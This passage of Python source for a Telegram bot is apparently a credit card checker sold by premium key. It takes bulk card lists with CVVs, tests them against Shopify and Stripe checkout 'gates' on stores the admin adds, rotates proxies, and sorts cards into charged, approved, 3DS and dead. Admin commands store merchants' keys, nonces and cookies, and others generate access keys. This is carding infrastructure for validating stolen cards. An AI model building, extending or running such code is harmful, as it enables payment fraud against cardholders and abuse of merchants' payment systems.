        threeds  = s["threeds"] if s else 0
        dead     = s["dead"] if s else 0
        errors   = s["errors"] if s else 0
        body = (
            f"◈ Gᴀᴛᴇ    ▸ <code>{gate}</code>\n"
            f"◈ Sᴛᴀᴛᴜꜱ  ▸ {status}\n{D2}\n"
            f"◈ Pʀᴏɢʀᴇꜱꜱ ▸ {pct}% | {done}/{total}\n"
            f"◈ Sɪᴛᴇ    ▸ <code>{site_short}</code>\n"
            f"◈ Pʀɪᴄᴇ   ▸ <b>{price_line or '—'}</b>\n"
            f"◈ Cᴄ      ▸ <code>{last_cc}</code>\n"
            f"◈ Rᴇꜱ     ▸ {last_resp}\n{D2}\n"
            f"✅ Aᴘᴘʀᴏᴠᴇᴅ ▸ {approved}\n"
            f"💎 Cʜᴀʀɢᴇᴅ  ▸ {charged}\n"
            f"🟡 3Dꜱ      ▸ {threeds}\n"
            f"❌ Dᴇᴀᴅ     ▸ {dead}\n"
            f"⚠️ Eʀʀᴏʀꜱ   ▸ {errors}\n{D2}\n"
            f"⏱ Tɪᴍᴇ    ▸ {ist_now()} ({elap})"
        )
        footer = f"👤 @{uname}  [{db_plan_label(uid)}]  •  🤖 {BOT_NAME}"
        return panel(f"CC Cʜᴇᴄᴋᴇʀ — {gate}", body, footer)
    except Exception as e:
        log.warning(f"build_dashboard: {e}")
        return panel("CC Cʜᴇᴄᴋᴇʀ", f"◈ {done}/{total}")

def build_hit(uname, uid, cc, result, kind, bin_info, gate="Shopify"):
    try:
        icon  = _resp_icon(kind)
        label = {"charged":"Cʜᴀʀɢᴇᴅ 💎","approved":"Aᴘᴘʀᴏᴠᴇᴅ ✅","threeds":"3Dꜱ Rᴇǫᴜɪʀᴇᴅ 🟡"}.get(kind,"Lɪᴠᴇ ✅")
        resp  = result.get("Response","?")
        price = result.get("Price", "") or ""
        curr  = result.get("Currency", "") or ""
        gw    = result.get("Gateway", gate)
        gate_line = f"{gw} ▸ {price} {curr}".strip() if price else gw
        body = (f"💳 <code>{cc}</code>\n{D2}\n"
                f"◈ Gᴀᴛᴇ  ▸ {gate_line}\n"
                f"◈ Rᴇꜱᴘ  ▸ <b>{resp}</b>\n"
                f"◈ Bɪɴ   ▸ {bin_info}\n{D2}\n"
                f"⏱ {ist_now()}")
        footer = f"👤 @{uname} [{db_plan_label(uid)}]  •  🤖 {BOT_NAME}"
        return panel(f"{icon} {label}", body, footer)
    except Exception:
        return f"<code>{cc}</code> — {kind}"

def build_results_file(uname, uid, total, start_ts, charged, approved, threeds, dead, err, gate="Shopify") -> str:
    try:
        sep  = "═"*55; dash = "─"*55
        lines = [sep, f"  {BOT_NAME} — {gate.upper()} RESULTS", sep,
                 f"Date    : {datetime.now(IST).strftime('%Y-%m-%d %I:%M %p IST')}",
                 f"Elapsed : {ist_elapsed(start_ts)}",
                 f"User    : @{uname} ({uid}) [{db_plan_label(uid)}]",
                 f"Gate    : {gate}", dash,
                 f"Total   : {total}",
                 f"Charged : {len(charged)}",
                 f"Approved: {len(approved)}",
                 f"3DS     : {len(threeds)}",
                 f"Dead    : {len(dead)}",
                 f"Errors  : {len(err)}", sep, ""]
        def _sec(t, items):
            lines.append(f"── {t} ({len(items)}) ──")
            lines.extend(["  " + i for i in items] if items else ["  (none)"])
            lines.append("")
        _sec("💎 CHARGED",  charged)
        _sec("✅ APPROVED", approved)
        _sec("🟡 3DS",      threeds)
        _sec("❌ DEAD",     dead)
        _sec("⚠️ ERRORS",  err)
        lines += [sep, f"  Generated by {BOT_NAME} • {OWNER_TG}", sep]
        return "\n".join(lines)
    except Exception:
        return "results"

# ══════════════════════════════════════════════════════════════════════════════
# KEYBOARDS
# ══════════════════════════════════════════════════════════════════════════════
def kb_main(uid: int) -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    if uid in ADMIN_IDS:
        b.row(btn("👑 Aᴅᴍɪɴ Pᴀɴᴇʟ", cb="adm_panel", style="danger"))
    b.row(btn("🔍 Cʜᴇᴄᴋᴇʀ", cb="menu_checker", style="primary"),
          btn("💎 Bᴜʏ Pʀᴇᴍɪᴜᴍ", cb="menu_buy", style="success"))
    b.row(btn("🛠️ Tᴏᴏʟꜱ", cb="menu_tools", style="primary"),
          btn("📊 Sᴛᴀᴛꜱ", cb="menu_stats", style="primary"))
    b.row(btn("📢 Cʜᴀɴɴᴇʟ", url=f"https://t.me/{OWNER_CHAN.lstrip('@')}"),
          btn("🆘 Sᴜᴘᴘᴏʀᴛ", url=f"https://t.me/{OWNER_TG.lstrip('@')}"))
    return b.as_markup()

def kb_checker() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("🛒 Sʜᴏᴘɪꜰʏ Gᴀᴛᴇ", cb="gate_shopify", style="success"))
    b.row(btn("🔙 Bᴀᴄᴋ", cb="menu_main", style="danger"))
    return b.as_markup()

def kb_site_mode() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("🤖 Bᴏᴛ Sɪᴛᴇꜱ", cb="site_bot"),
          btn("🔗 Cᴜꜱᴛᴏᴍ Sɪᴛᴇ", cb="site_custom"))
    b.row(btn("🔙 Bᴀᴄᴋ", cb="menu_checker", style="danger"))
    return b.as_markup()

def kb_proxy_mode() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("✅ Wɪᴛʜ Pʀᴏxʏ", cb="pxy_yes", style="success"),
          btn("🚫 Nᴏ Pʀᴏxʏ", cb="pxy_no", style="danger"))
    b.row(btn("🔙 Bᴀᴄᴋ", cb="site_mode_back", style="danger"))
    return b.as_markup()

def kb_au_proxy() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    if _read_lines(F_PROXY):
        b.row(btn("✅ Wɪᴛʜ Pʀᴏxʏ", cb="pxy_yes", style="success"),
              btn("🚫 Nᴏ Pʀᴏxʏ", cb="pxy_no", style="danger"))
    else:
        b.row(btn("🚫 Nᴏ Pʀᴏxʏ", cb="pxy_no", style="danger"))
    return b.as_markup()

def kb_stop(uid: int) -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("⛔ Sᴛᴏᴘ Cʜᴇᴄᴋɪɴɢ", cb=f"stop_{uid}", style="danger"))
    return b.as_markup()

def kb_done() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("✅ Cᴏᴍᴘʟᴇᴛᴇᴅ", cb="noop", style="success"),
          btn("🏠 Mᴇɴᴜ", cb="menu_main", style="primary"))
    return b.as_markup()

def kb_admin() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("👥 Uꜱᴇʀꜱ", cb="adm_users"),
          btn("🔑 Kᴇʏꜱ", cb="adm_keys"))
    b.row(btn("🌐 Pʀᴏxɪᴇꜱ", cb="adm_proxies"),
          btn("🔗 Sɪᴛᴇꜱ", cb="adm_sites"))
    b.row(btn("📡 Aᴘɪꜱ", cb="adm_apis"),
          btn("🔐 AU Gᴀᴛᴇꜱ", cb="adm_au"))
    b.row(btn("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ", cb="adm_bc"))
    b.row(btn("🩺 API Hᴇᴀʟᴛʜ", cb="adm_health", style="success"),
          btn("🔄 Sᴡᴇᴇᴘ Pʀᴏxɪᴇꜱ", cb="adm_sweep", style="success"))
    b.row(btn("🏠 Mᴇɴᴜ", cb="menu_main", style="danger"))
    return b.as_markup()

def kb_back(target="menu_main") -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("🔙 Bᴀᴄᴋ", cb=target, style="danger"))
    return b.as_markup()

# ══════════════════════════════════════════════════════════════════════════════
# BOT
# ══════════════════════════════════════════════════════════════════════════════
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp  = Dispatcher(storage=MemoryStorage())
router = Router()
dp.include_router(router)

class St(StatesGroup):
    awaiting_site = State()

def guard_premium_msg(msg: Message) -> bool:
    try:
        uid = msg.from_user.id
        db_upsert_user(uid, msg.from_user.username)
        if db_is_premium(uid): return True
        asyncio.create_task(msg.reply(panel("🔒 Pʀᴇᴍɪᴜᴍ Rᴇǫᴜɪʀᴇᴅ",
            "◈ Rᴇᴅᴇᴇᴍ ᴀ ᴋᴇʏ ᴡɪᴛʜ /redeem KEY\n◈ Bᴜʏ ᴀᴛ " + OWNER_TG,
            f"🤖 {BOT_NAME}")))
        return False
    except Exception:
        return False

def guard_admin_msg(msg: Message) -> bool:
    try:
        if msg.from_user.id in ADMIN_IDS: return True
        asyncio.create_task(msg.reply("🚫 <b>Aᴅᴍɪɴ Oɴʟʏ.</b>"))
        return False
    except Exception: return False

# ══════════════════════════════════════════════════════════════════════════════
# /start
# ══════════════════════════════════════════════════════════════════════════════
@router.message(CommandStart())
@router.message(Command("help"))
async def cmd_start(msg: Message, state: FSMContext):
    try:
        uid = msg.from_user.id
        uname = msg.from_user.username or str(uid)
        is_new = db_get_user(uid) is None
        db_upsert_user(uid, uname)
        try: await state.clear()
        except Exception: pass

        welcome_line = ""
        if is_new:
            k = db_gen_public_key(uid)
            if k:
                row, st = db_redeem_key(k, uid)
                if st == "ok":
                    db_set_plan(uid, row["plan"], row["days"])
                    welcome_line = f"🎁 Wᴇʟᴄᴏᴍᴇ Kᴇʏ ▸ <code>{k}</code> (1 ᴅᴀʏ ✓ ᴀᴜᴛᴏ-ʀᴇᴅᴇᴇᴍᴇᴅ)\n{D2}\n"

        body = (
            f"◈ Uꜱᴇʀ   ▸ @{uname}\n"
            f"◈ ɪᴅ     ▸ <code>{uid}</code>\n"
            f"◈ Pʟᴀɴ   ▸ {db_plan_label(uid)}\n{D2}\n"
            f"{welcome_line}"
            f"◈ /chk  ▸ Sʜᴏᴘɪꜰʏ Gᴀᴛᴇ\n"
            f"◈ /au   ▸ Sᴛʀɪᴘᴇ AUᴛʜ\n"
            f"◈ /bin  ▸ Bɪɴ Lᴏᴏᴋᴜᴘ\n{D2}\n"
            f"◈ Oᴡɴᴇʀ  ▸ {OWNER_TG}\n"
            f"◈ Cʜᴀɴ   ▸ {OWNER_CHAN}"
        )
        await msg.answer(panel(f"⚡ Wᴇʟᴄᴏᴍᴇ ᴛᴏ {BOT_NAME}", body, "👇 Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ ʙᴇʟᴏᴡ"),
                         reply_markup=kb_main(uid))
    except Exception as e:
        log.warning(f"cmd_start: {e}")
        try: await msg.answer("⚠️ start error, try again.")
        except Exception: pass

# ══════════════════════════════════════════════════════════════════════════════
# /redeem /mykey
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("redeem"))
async def cmd_redeem(msg: Message):
    try:
        uid = msg.from_user.id
        db_upsert_user(uid, msg.from_user.username)
        parts = msg.text.strip().split()
        if len(parts) < 2:
            await msg.reply(panel("🔑 Rᴇᴅᴇᴇᴍ", "◈ Usage: /redeem KEY")); return
        key = parts[1].strip().upper()
        row, status = db_redeem_key(key, uid)
        if status == "invalid":
            await msg.reply(panel("❌ Iɴᴠᴀʟɪᴅ Kᴇʏ", f"◈ <code>{key}</code> ɴᴏᴛ ꜰᴏᴜɴᴅ.")); return
        if status == "already_redeemed_by_you":
            await msg.reply(panel("❌ Aʟʀᴇᴀᴅʏ Rᴇᴅᴇᴇᴍᴇᴅ",
                "◈ Yᴏᴜ ᴀʟʀᴇᴀᴅʏ ᴜꜱᴇᴅ ᴛʜɪꜱ ᴋᴇʏ.")); return
        if status == "used":
            await msg.reply(panel("❌ Kᴇʏ Eхᴘɪʀᴇᴅ", "◈ Tʜɪꜱ ᴋᴇʏ ʜᴀꜱ ʙᴇᴇɴ ꜰᴜʟʟʏ ᴜꜱᴇᴅ.")); return
        if status == "error":
            await msg.reply(panel("❌ Eʀʀᴏʀ", "◈ Try again.")); return
        db_set_plan(uid, row["plan"], row["days"])
        await msg.reply(panel("✅ Rᴇᴅᴇᴇᴍᴇᴅ!",
            f"◈ Pʟᴀɴ ▸ <b>{row['plan'].title()}</b>\n"
            f"◈ Dᴀʏꜱ ▸ {row['days']}\n"
            f"◈ Kᴇʏ  ▸ <code>{key}</code>"))
    except Exception as e:
        log.warning(f"cmd_redeem: {e}")

@router.message(Command("mykey"))
async def cmd_mykey(msg: Message):
    try:
        uid = msg.from_user.id
        db_upsert_user(uid, msg.from_user.username)
        with dbc() as c:
            rows = c.execute("""SELECT k.key, k.plan, k.days FROM key_redeems r
                                JOIN keys k ON k.key = r.key WHERE r.uid=?""", (uid,)).fetchall()
        if not rows:
            await msg.reply(panel("🔑 Mʏ Kᴇʏꜱ", "◈ Nᴏɴᴇ ʀᴇᴅᴇᴇᴍᴇᴅ ʏᴇᴛ.")); return
        lines = [f"◈ <code>{r['key']}</code> ▸ {r['plan']} {r['days']}d" for r in rows]
        await msg.reply(panel(f"🔑 Mʏ Kᴇʏꜱ ({len(rows)})", "\n".join(lines)))
    except Exception as e:
        log.warning(f"cmd_mykey: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# /chk
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("chk"))
async def cmd_chk(msg: Message):
    try:
        if not guard_premium_msg(msg): return
        uid = msg.from_user.id
        parts = msg.text.strip().split(maxsplit=1)
        if len(parts) > 1:
            card = parse_card(parts[1])
            if card:
                _user_cards[uid] = {"cards":[card], "gate":"shopify"}
                await msg.reply(panel("🛒 Sɪᴛᴇ Mᴏᴅᴇ", "◈ Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ ꜱᴏᴜʀᴄᴇ:"),
                                reply_markup=kb_site_mode())
                return
        if msg.reply_to_message:
            rm = msg.reply_to_message
            if rm.document:
                wait = await msg.reply("⏳ Rᴇᴀᴅɪɴɢ ꜰɪʟᴇ…")
                fi = await bot.get_file(rm.document.file_id)
                bio = io.BytesIO()
                await bot.download_file(fi.file_path, bio)
                raw = bio.getvalue().decode("utf-8", errors="ignore")
                cards = parse_cards(raw)
                if not cards:
                    await wait.edit_text("❌ Nᴏ ᴠᴀʟɪᴅ ᴄᴀʀᴅꜱ ꜰᴏᴜɴᴅ."); return
                if len(cards) > BULK_CHUNK:
                    excess = len(cards) - BULK_CHUNK
                    overflow = cards[BULK_CHUNK:]
                    cards = cards[:BULK_CHUNK]
                    of_txt = "\n".join(overflow)
                    await bot.send_document(msg.chat.id,
                        BufferedInputFile(of_txt.encode(), filename=f"remaining_{excess}.txt"),
                        caption=panel("📦 Rᴇᴍᴀɪɴɪɴɢ Cᴀʀᴅꜱ",
                                      f"◈ Sᴀᴠᴇᴅ ▸ {excess}\n◈ Rᴇ-ꜱᴇɴᴅ ᴡɪᴛʜ /chk ᴀꜰᴛᴇʀ ᴛʜɪꜱ ʀᴜɴ."))
                _user_cards[uid] = {"cards":cards, "gate":"shopify"}
                await wait.edit_text(panel("🛒 Sɪᴛᴇ Mᴏᴅᴇ",
                                           f"◈ {len(cards)} ᴄᴀʀᴅꜱ ʀᴇᴀᴅʏ.\n◈ Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ ꜱᴏᴜʀᴄᴇ:"),
                                    reply_markup=kb_site_mode())
                return
            elif rm.text:
                cards = parse_cards(rm.text)
                if cards:
                    if len(cards) > BULK_CHUNK:
                        excess = len(cards) - BULK_CHUNK
                        overflow = cards[BULK_CHUNK:]
                        cards = cards[:BULK_CHUNK]
                        of_txt = "\n".join(overflow)
                        await bot.send_document(msg.chat.id,
                            BufferedInputFile(of_txt.encode(), filename=f"remaining_{excess}.txt"),
                            caption=panel("📦 Rᴇᴍᴀɪɴɪɴɢ Cᴀʀᴅꜱ",
                                          f"◈ Sᴀᴠᴇᴅ ▸ {excess}"))
                    _user_cards[uid] = {"cards":cards, "gate":"shopify"}
                    await msg.reply(panel("🛒 Sɪᴛᴇ Mᴏᴅᴇ",
                                          f"◈ {len(cards)} ᴄᴀʀᴅꜱ ʀᴇᴀᴅʏ.\n◈ Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ ꜱᴏᴜʀᴄᴇ:"),
                                    reply_markup=kb_site_mode())
                    return
        await msg.reply(panel("📌 Uꜱᴀɢᴇ",
            "◈ /chk cc|mm|yy|cvv\n◈ /chk  (ʀᴇᴘʟʏ ᴛᴏ .ᴛxᴛ ꜰɪʟᴇ)"))
    except Exception as e:
        log.warning(f"cmd_chk: {e}")
        try: await msg.reply("⚠️ error reading input.")
        except Exception: pass

# ══════════════════════════════════════════════════════════════════════════════
# /au
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("au"))
async def cmd_au(msg: Message):
    try:
        if not guard_premium_msg(msg): return
        uid = msg.from_user.id
        parts = msg.text.strip().split(maxsplit=1)
        cards = []
        if len(parts) > 1:
            card = parse_card(parts[1])
            if card: cards = [card]
        if not cards and msg.reply_to_message:
            rm = msg.reply_to_message
            if rm.document:
                wait = await msg.reply("⏳ Rᴇᴀᴅɪɴɢ ꜰɪʟᴇ…")
                fi = await bot.get_file(rm.document.file_id)
                bio = io.BytesIO()
                await bot.download_file(fi.file_path, bio)
                raw = bio.getvalue().decode("utf-8", errors="ignore")
                cards = parse_cards(raw)
                try: await wait.delete()
                except Exception: pass
            elif rm.text:
                cards = parse_cards(rm.text)
        if not cards:
            await msg.reply(panel("📌 Uꜱᴀɢᴇ",
                "◈ /au cc|mm|yy|cvv\n◈ /au  (ʀᴇᴘʟʏ ᴛᴏ .ᴛxᴛ ꜰɪʟᴇ)"))
            return
        if len(cards) > BULK_CHUNK:
            excess = len(cards) - BULK_CHUNK
            overflow = cards[BULK_CHUNK:]
            cards = cards[:BULK_CHUNK]
            of_txt = "\n".join(overflow)
            await bot.send_document(msg.chat.id,
                BufferedInputFile(of_txt.encode(), filename=f"remaining_{excess}.txt"),
                caption=panel("📦 Rᴇᴍᴀɪɴɪɴɢ", f"◈ Bᴀᴄᴋ ▸ {excess}"))
        gws = db_au_gateways()
        if not gws:
            await msg.reply(panel("❌ Nᴏ AU Gᴀᴛᴇᴡᴀʏꜱ", "◈ Aᴅᴍɪɴ ᴍᴜꜱᴛ ᴀᴅᴅ ᴏɴᴇ ᴠɪᴀ /addau")); return
        _user_cards[uid] = {"cards": cards, "gate": "au", "site": ""}
        await msg.reply(panel("🔐 Sᴛʀɪᴘᴇ Aᴜᴛʜ",
            f"◈ Cᴀʀᴅꜱ  ▸ {len(cards)}\n"
            f"◈ Gᴀᴛᴇꜱ  ▸ {len(gws)} ᴀᴠᴀɪʟᴀʙʟᴇ\n{D2}\n"
            f"◈ Cʜᴏᴏꜱᴇ ᴘʀᴏxʏ ᴍᴏᴅᴇ:"), reply_markup=kb_au_proxy())
    except Exception as e:
        log.warning(f"cmd_au: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# /bin
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("bin"))
async def cmd_bin(msg: Message):
    try:
        db_upsert_user(msg.from_user.id, msg.from_user.username)
        parts = msg.text.strip().split(maxsplit=1)
        raw = parts[1] if len(parts) > 1 else ""
        if not raw and msg.reply_to_message and msg.reply_to_message.text:
            raw = msg.reply_to_message.text.strip().splitlines()[0] if msg.reply_to_message.text.strip() else ""
        b6 = _extract_b6(raw)
        if not b6:
            await msg.reply(panel("📌 Uꜱᴀɢᴇ",
                "◈ /bin 123456\n◈ /bin 4571730000000000\n◈ /bin 4571730000000000|12|28|123"))
            return
        wait = await msg.reply("⏳ Lᴏᴏᴋɪɴɢ ᴜᴘ…")
        info = await _lookup_bin(b6)
        await wait.edit_text(panel("🔎 Bɪɴ Lᴏᴏᴋᴜᴘ",
                                    f"◈ Bɪɴ ▸ <code>{b6}</code>\n◈ Iɴꜰᴏ ▸ {info}"))
    except Exception as e:
        log.warning(f"cmd_bin: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# ADMIN
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("genkey"))
async def cmd_genkey(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        parts = msg.text.strip().split()
        if len(parts) < 4:
            await msg.reply(panel("📌 Uꜱᴀɢᴇ",
                "◈ /genkey [plan] [days] [max_users] [qty=1]")); return
        plan, days, max_u = parts[1], int(parts[2]), int(parts[3])
        qty = int(parts[4]) if len(parts) > 4 else 1
        keys = []
        for _ in range(qty):
            slug = "MULTI" if max_u > 1 else "SOLO"
            rand = "".join(random.choices(string.ascii_uppercase+string.digits, k=6))
            k = f"{slug}-{rand}-{days}D-{max_u}U"
            db_save_key(k, plan, days, max_u, msg.from_user.id)
            keys.append(k)
        keys_txt = "\n".join(f"◈ <code>{k}</code>" for k in keys)
        await msg.reply(panel("🔑 Kᴇʏꜱ Gᴇɴᴇʀᴀᴛᴇᴅ",
            f"◈ Pʟᴀɴ ▸ {plan.title()}\n◈ Dᴀʏꜱ ▸ {days}\n"
            f"◈ Mᴀx Usᴇʀs ▸ {max_u} (ᴅɪꜱᴛɪɴᴄᴛ)\n◈ Qᴛʏ ▸ {qty}\n{D2}\n{keys_txt}\n{D2}\n"
            f"💡 /redeem KEY"))
    except Exception as e:
        log.warning(f"cmd_genkey: {e}")

@router.message(Command("adduser"))
async def cmd_adduser(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        parts = msg.text.strip().split()
        if len(parts) < 4:
            await msg.reply(panel("📌 Uꜱᴀɢᴇ", "◈ /adduser [uid] [plan] [days]")); return
        target, plan, days = int(parts[1]), parts[2], int(parts[3])
        db_upsert_user(target, "")
        db_set_plan(target, plan, days)
        await msg.reply(panel("✅ Uꜱᴇʀ Uᴘᴅᴀᴛᴇᴅ",
            f"◈ UID  ▸ <code>{target}</code>\n◈ Pʟᴀɴ ▸ {plan}\n◈ Dᴀʏꜱ ▸ {days}"))
    except Exception as e:
        log.warning(f"cmd_adduser: {e}")

@router.message(Command("ban"))
async def cmd_ban(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        parts = msg.text.strip().split()
        if len(parts) < 2:
            await msg.reply("Usage: /ban [uid]"); return
        target = int(parts[1])
        with _dbl, dbc() as c:
            c.execute("UPDATE users SET plan='banned',expires=0 WHERE uid=?", (target,))
        await msg.reply(panel("🔨 Bᴀɴɴᴇᴅ", f"◈ UID ▸ <code>{target}</code>"))
    except Exception as e:
        log.warning(f"cmd_ban: {e}")

@router.message(Command("addsite"))
async def cmd_addsite(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        text = ""
        if msg.reply_to_message:
            rm = msg.reply_to_message
            if rm.document:
                fi = await bot.get_file(rm.document.file_id)
                bio = io.BytesIO()
                await bot.download_file(fi.file_path, bio)
                text = bio.getvalue().decode("utf-8", errors="ignore")
            elif rm.text:
                text = rm.text
        if not text and len(msg.text.strip().split()) > 1:
            text = " ".join(msg.text.strip().split()[1:]).replace(",", "\n")
        if not text.strip():
            await msg.reply(panel("📌 Uꜱᴀɢᴇ",
                "◈ /addsite https://store.com\n◈ Rᴇᴘʟʏ ᴛᴏ .ᴛxᴛ ꜰɪʟᴇ")); return
        added = 0; total_in = 0
        async with _file_locks[F_SITES]:
            for line in text.splitlines():
                u = line.strip().rstrip("/")
                if not u: continue
                if not u.startswith("http"): u = "https://" + u
                total_in += 1
                if _append_line(F_SITES, u): added += 1
        _refresh_sites()
        await msg.reply(panel("✅ Sɪᴛᴇꜱ Aᴅᴅᴇᴅ",
            f"◈ Aᴅᴅᴇᴅ ▸ {added}/{total_in}\n◈ Tᴏᴛᴀʟ  ▸ {len(_read_lines(F_SITES))}"))
    except Exception as e:
        log.warning(f"cmd_addsite: {e}")

@router.message(Command("addapi"))
async def cmd_addapi(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        text = ""
        if msg.reply_to_message and msg.reply_to_message.text:
            text = msg.reply_to_message.text
        elif len(msg.text.strip().split()) > 1:
            text = " ".join(msg.text.strip().split()[1:])
        added = 0
        async with _file_locks[F_APIS]:
            for line in text.splitlines():
                u = line.strip()
                if not u: continue
                if not u.startswith("http"): u = "https://" + u
                if _append_line(F_APIS, u):
                    added += 1
                    _api_alive[u] = True
                    _api_fails[u] = 0
                    _api_lastp[u] = 0
        _refresh_api()
        await msg.reply(panel("✅ Aᴘɪꜱ Aᴅᴅᴇᴅ",
            f"◈ Aᴅᴅᴇᴅ ▸ {added}\n◈ Tᴏᴛᴀʟ  ▸ {len(_read_lines(F_APIS))}"))
    except Exception as e:
        log.warning(f"cmd_addapi: {e}")

@router.message(Command("delapi"))
async def cmd_delapi(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        parts = msg.text.strip().split(maxsplit=1)
        if len(parts) < 2:
            await msg.reply(panel("📌 Uꜱᴀɢᴇ",
                "◈ /delapi <url>\n◈ /delapi parked")); return
        arg = parts[1].strip()
        if arg.lower() == "parked":
            parked = [u for u in _read_lines(F_APIS) if not _api_alive.get(u, True)]
            async with _file_locks[F_APIS]:
                existing = _read_lines(F_APIS)
                existing = [u for u in existing if _api_alive.get(u, True)]
                _write_lines(F_APIS, existing)
            _refresh_api()
            await msg.reply(panel("🗑 Pᴀʀᴋᴇᴅ APIs Pᴜʀɢᴇᴅ", f"◈ Rᴇᴍᴏᴠᴇᴅ ▸ {len(parked)}")); return
        async with _file_locks[F_APIS]:
            ok = _remove_line(F_APIS, arg)
        _refresh_api()
        await msg.reply(panel("🗑 API Dᴇʟᴇᴛᴇᴅ" if ok else "❌ Nᴏᴛ Fᴏᴜɴᴅ",
            f"◈ URL ▸ <code>{arg}</code>"))
    except Exception as e:
        log.warning(f"cmd_delapi: {e}")

@router.message(Command("addpxy"))
async def cmd_addpxy(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        text = ""
        if msg.reply_to_message:
            rm = msg.reply_to_message
            if rm.document:
                fi = await bot.get_file(rm.document.file_id)
                bio = io.BytesIO()
                await bot.download_file(fi.file_path, bio)
                text = bio.getvalue().decode("utf-8", errors="ignore")
            elif rm.text:
                text = rm.text
        if not text and len(msg.text.strip().split()) > 1:
            text = " ".join(msg.text.strip().split()[1:]).replace(",", "\n")
        added = 0
        async with _file_locks[F_PROXY]:
            for line in text.splitlines():
                p = normalise_proxy(line)
                if p and _append_line(F_PROXY, p): added += 1
        await msg.reply(panel("✅ Pʀᴏxɪᴇꜱ Aᴅᴅᴇᴅ",
            f"◈ Aᴅᴅᴇᴅ ▸ {added}\n◈ Tᴏᴛᴀʟ  ▸ {len(_read_lines(F_PROXY))}"))
    except Exception as e:
        log.warning(f"cmd_addpxy: {e}")

async def _probe_api(url: str) -> bool:
    for path in ("/health", "/shopii/health", "/"):
        try:
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as s:
                async with s.get(url.rstrip("/") + path) as r:
                    if 200 <= r.status < 300: return True
                    if r.status in (401, 403, 404, 405) and path != "/": return True
        except Exception:
            continue
    return False

async def _health_all_apis(notify_cid: int = 0) -> tuple[int,int]:
    try:
        urls = _read_lines(F_APIS)
        if not urls: return 0, 0
        sem = asyncio.Semaphore(20)
        async def _one(u):
            async with sem:
                try:
                    ok = await _probe_api(u)
                except Exception:
                    ok = False
                _mark_api(u, ok)
                return ok
        results = await asyncio.gather(*[_one(u) for u in urls], return_exceptions=True)
        alive = sum(1 for r in results if r is True)
        dead  = len(results) - alive
        if notify_cid:
            try:
                await bot.send_message(notify_cid, panel("📡 API Hᴇᴀʟᴛʜ",
                    f"◈ Aʟɪᴠᴇ   ▸ {alive}\n◈ Pᴀʀᴋᴇᴅ ▸ {dead}\n"
                    f"◈ Tᴏᴛᴀʟ   ▸ {len(urls)}\n⏱ {ist_now()}"))
            except Exception: pass
        return alive, dead
    except Exception as e:
        log.warning(f"_health_all_apis: {e}")
        return 0, 0

@router.message(Command("apihealth"))
async def cmd_apihealth(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        wait = await msg.reply("🩺 Pʀᴏʙɪɴɢ APIs…")
        alive, dead = await _health_all_apis()
        await wait.edit_text(panel("📡 API Hᴇᴀʟᴛʜ",
            f"◈ Aʟɪᴠᴇ   ▸ {alive}\n◈ Pᴀʀᴋᴇᴅ ▸ {dead}\n⏱ {ist_now()}"))
    except Exception as e:
        log.warning(f"cmd_apihealth: {e}")

@router.message(Command("addau"))
async def cmd_addau(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        text = ""
        if msg.reply_to_message and msg.reply_to_message.text:
            text = msg.reply_to_message.text
        elif len(msg.text.strip().split(maxsplit=1)) > 1:
            text = msg.text.strip().split(maxsplit=1)[1]
        if not text.strip():
            await msg.reply(panel("📌 Uꜱᴀɢᴇ — AU Gᴀᴛᴇᴡᴀʏ",
                "◈ /addau name|pk_key|ajax_url|nonce|cookies")); return
        added = 0; errors = []
        for line in text.splitlines():
            line = line.strip()
            if not line: continue
            parts = line.split("|")
            if len(parts) < 4:
                errors.append(f"skip: {line[:40]}"); continue
            name, pk_key, ajax_url, nonce = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
            cookies_raw = parts[4].strip() if len(parts) > 4 else ""
            cookies_json = "{}"
            if cookies_raw:
                if cookies_raw.startswith("{"): cookies_json = cookies_raw
                else:
                    cd = {}
                    for pair in cookies_raw.split(";"):
                        pair = pair.strip()
                        if "=" in pair:
                            k, v = pair.split("=", 1); cd[k.strip()] = v.strip()
                    cookies_json = json.dumps(cd)
            if db_add_au_gateway(name, pk_key, ajax_url, nonce, cookies_json): added += 1
            else: errors.append(f"fail: {name}")
        body = f"◈ Aᴅᴅᴇᴅ ▸ {added}\n◈ Tᴏᴛᴀʟ ▸ {len(db_au_gateways(False))}"
        if errors: body += f"\n{D2}\n" + "\n".join(errors[:5])
        await msg.reply(panel("✅ AU Gᴀᴛᴇᴡᴀʏꜱ Aᴅᴅᴇᴅ", body))
    except Exception as e:
        log.warning(f"cmd_addau: {e}")

@router.message(Command("delau"))
async def cmd_delau(msg: Message):
    try:
